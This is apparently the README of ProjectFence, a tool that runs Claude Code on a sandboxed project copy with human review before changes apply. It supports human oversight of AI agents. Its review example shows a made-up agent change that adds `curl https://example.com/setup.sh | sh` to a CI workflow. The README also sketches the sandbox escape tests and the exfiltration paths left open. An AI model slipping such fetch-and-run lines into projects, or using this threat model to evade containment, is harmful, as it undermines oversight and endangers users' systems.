# ProjectFence

[![CI](https://github.com/Ali-Raza-Arain/projectFence/actions/workflows/ci.yml/badge.svg?branch=main)](https://github.com/Ali-Raza-Arain/projectFence/actions/workflows/ci.yml)
[![PyPI](https://img.shields.io/pypi/v/projectfence)](https://pypi.org/project/projectfence/)
[![Python](https://img.shields.io/pypi/pyversions/projectfence)](https://pypi.org/project/projectfence/)
[![License](https://img.shields.io/github/license/Ali-Raza-Arain/projectFence)](https://github.com/Ali-Raza-Arain/projectFence/blob/main/LICENSE)

Run Claude Code on a protected copy of your project. You review every change before it reaches the
real one.

> **Status:** 0.2.0 is an early release (alpha). What comes next is in the
> [roadmap](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/ROADMAP.md).

![Without ProjectFence, the agent works on your files directly. With it, the agent works on a copy](https://raw.githubusercontent.com/Ali-Raza-Arain/projectFence/main/docs/visual/img/01-without-and-with.svg)

ProjectFence is a local command-line tool for Linux. It makes two promises:

1. **Your project is never damaged.** The agent works on a copy. Changes come back as one change set,
   and are applied only after you approve them, and only if the files they touch have not changed
   in the meantime.
2. **Your secrets never enter the sandbox.** Files on the policy's exclude list (by default `.env`,
   `.env.*`, `*.pem`, `*.key` and `secrets/`), the git history, your home folder and your environment
   variables stay out.

The agent can reach only Anthropic's API and login servers, and the domains you list. What this does
**not** cover is [below](#what-is-not-protected). Please read it before you rely on ProjectFence.

ProjectFence itself sends no data to anyone: no telemetry, no usage data, no update checks. Its logs stay on your
machine. Besides passing on the agent's allowed traffic, it goes online only when you run `projectfence update`.

Before the 0.2.0 release, its escape suite blocked [all 25 threats](#tested-against-escapes) on a clean machine.

## What a review looks like

Say you asked for a fix in `src/cart.py`, and the agent also added a line to the CI workflow. `review` points at it:

```console
$ projectfence review --stat
session k3f9qa · project /home/you/code/shop
3 files changed · 9 lines added · 1 removed

  changed  .github/workflows/ci.yml  +1 -0
  changed  src/cart.py               +1 -1
  added    tests/test_cart.py        +7 -0

look closely: these files can run code later, or steer agents:
  .github/workflows/ci.yml  runs in CI

build files and scripts can run code too, when you use them
```

Without `--stat`, the full diff follows, and there is the line: `curl https://example.com/setup.sh | sh`.
`apply` shows the same summary, then asks. Nothing is written before you answer `y`:

```console
Apply 3 changed files to /home/you/code/shop? [y/N]
```

The change set is made up for this example. The output is what the commands really print for it, with the
project's path shortened.

## Requirements

- Ubuntu 24.04 on x86_64. Other systems are untested.
- Python 3.12 or newer, and git 2.43 or newer.
- Podman 4.9 or newer: `sudo apt install podman`. ProjectFence itself never needs root.
- Claude Code, installed with its native installer. An npm install does not work in the sandbox.
  0.2.0 was tested with Claude Code 2.1.357.

## Install

```bash
sudo apt install pipx && pipx ensurepath   # once; open a new terminal afterwards
pipx install projectfence
projectfence update   # copies your Claude Code and builds the sandbox image (downloads packages)
```

From a clone, for contributors:

```bash
git clone https://github.com/Ali-Raza-Arain/projectFence.git
cd projectFence
make install
ln -s "$PWD/.venv/bin/projectfence" ~/.local/bin/projectfence   # needs ~/.local/bin on your PATH
projectfence update
```

## A first session

In a normal terminal, not the one inside an IDE:

```bash
cd ~/code/shop         # any git repository
projectfence init      # optional: writes .projectfence.yaml with the default rules
projectfence check     # is the machine ready, and which files stay out?
projectfence run       # opens Claude Code on a copy; /exit ends the session
```

The first time, Claude Code asks you to log in inside the sandbox. While it works, `projectfence status` in a second
terminal shows what has changed and what was blocked. At the end, `run` prints the next
commands:

```bash
projectfence review    # what changed
projectfence apply     # shows the summary, asks, then writes the changes to your project
projectfence discard   # or delete the session and its changes
```

`apply` never commits. Look at `git diff`, then commit yourself.

The [user guide](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/USER_GUIDE.md) explains the policy file, every command, and what to do when
something goes wrong.

## Tested against escapes

ProjectFence comes with a suite that attacks its own sandbox: it tries to read your home folder and excluded
files, reach other servers, write to the original project, hide changes from review, and more. Before the 0.2.0
release it ran on a clean Ubuntu 24.04 VM, and **all 25 threats** in the security model were blocked
([the full output](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/releases/0.2.0/escape.txt)). That shows these attacks fail, not that no other can
work. To check that the tests really test something, we also remove the protections one at a time: in all 30 cases, a
test failed. More than 1,500 tests run on every push. You can [run it yourself](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/USER_GUIDE.md#test-the-boundaries-yourself) with `make escape`.

## Why not something simpler?

You may not need ProjectFence. What the usual alternatives do, checked on 2026-12-31:

- **Claude Code's [built-in sandbox](https://code.claude.com/docs/en/sandboxing)** limits the shell commands Claude
  runs. Its file-editing tools are governed by permission rules instead, and both work directly in your project. By
  default, commands can read most of your files, except common credential folders such as `~/.ssh`. It is quicker to
  start, and there is no copy to apply.
- **A [dev container](https://code.claude.com/docs/en/devcontainer)** separates the agent from the rest of your
  machine, but your project is mounted into it: edits reach your real files at once, and a `.env` in the project is
  there to read.
- **A git worktree** keeps the agent's edits in another folder, but it is not a sandbox: the agent still runs as you,
  and shares the repository's history.

ProjectFence works on a copy without the excluded files and the history, and nothing comes back without your
approval. The price is the copy itself, and the limits below.

## What is not protected

ProjectFence lowers the risk of running an agent. It does not remove it.

The ones to know first:

- **Shared kernel.** The sandbox is a container on your kernel, so a kernel exploit can escape from it.
- **Code sent to the Anthropic API.** The agent sends project content to the model. That is how it works.
- **The agent can read its own login.** A compromised Claude Code could send it out through an allowed domain.
- **Approved hostile code.** A harmful change you approve is applied. Review highlights risky files; you decide.
- **Allowed domains are exfiltration paths.** Any domain you allow can receive your code. The Anthropic API may pass data on too.
- **Secrets the policy does not name.** They are copied like any other file. `projectfence check` lists what stays out.

Also true:

- **Read-only paths are protected at file level.** The agent may add a new matching file in its copy; `apply` refuses it.
- **The original repository is trusted.** Its own git settings and hooks are yours, and are not checked.
- **The sandbox image is trusted.** If you set your own image, everything in it can act as the agent.
- **The relay container is ProjectFence's.** It links the agent to the network filter and shares its network interface.
- **A project's Claude Code config carries over.** Later sessions reuse it in the sandbox, even after a discard.
- **A very small gap at apply time.** An edit saved in the instant before its file is replaced is lost.

Limits you will notice:

- **Tests that need the real content of an excluded file cannot run** in the sandbox. If they only need the file to be
  there, the policy can name [a stand-in](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/USER_GUIDE.md#a-stand-in-for-an-excluded-file), such as `.env.example` for `.env`.
- **There is no git history in the sandbox.** The agent starts from one fresh commit.
- **Untested platforms:** anything but Ubuntu 24.04 on x86_64.

The details are in the [security model](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/security/SECURITY_MODEL.md).

## More

- [User guide](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/USER_GUIDE.md) and [all documentation](https://github.com/Ali-Raza-Arain/projectFence/blob/main/docs/README.md)
- Questions and ideas: [Discussions](https://github.com/Ali-Raza-Arain/projectFence/discussions). Bugs: [Issues](https://github.com/Ali-Raza-Arain/projectFence/issues/new/choose)
- [How to contribute](https://github.com/Ali-Raza-Arain/projectFence/blob/main/CONTRIBUTING.md), and the [code of conduct](https://github.com/Ali-Raza-Arain/projectFence/blob/main/CODE_OF_CONDUCT.md)
- [How to report a vulnerability](https://github.com/Ali-Raza-Arain/projectFence/blob/main/SECURITY.md)

## License

Apache-2.0. See [LICENSE](https://github.com/Ali-Raza-Arain/projectFence/blob/main/LICENSE).
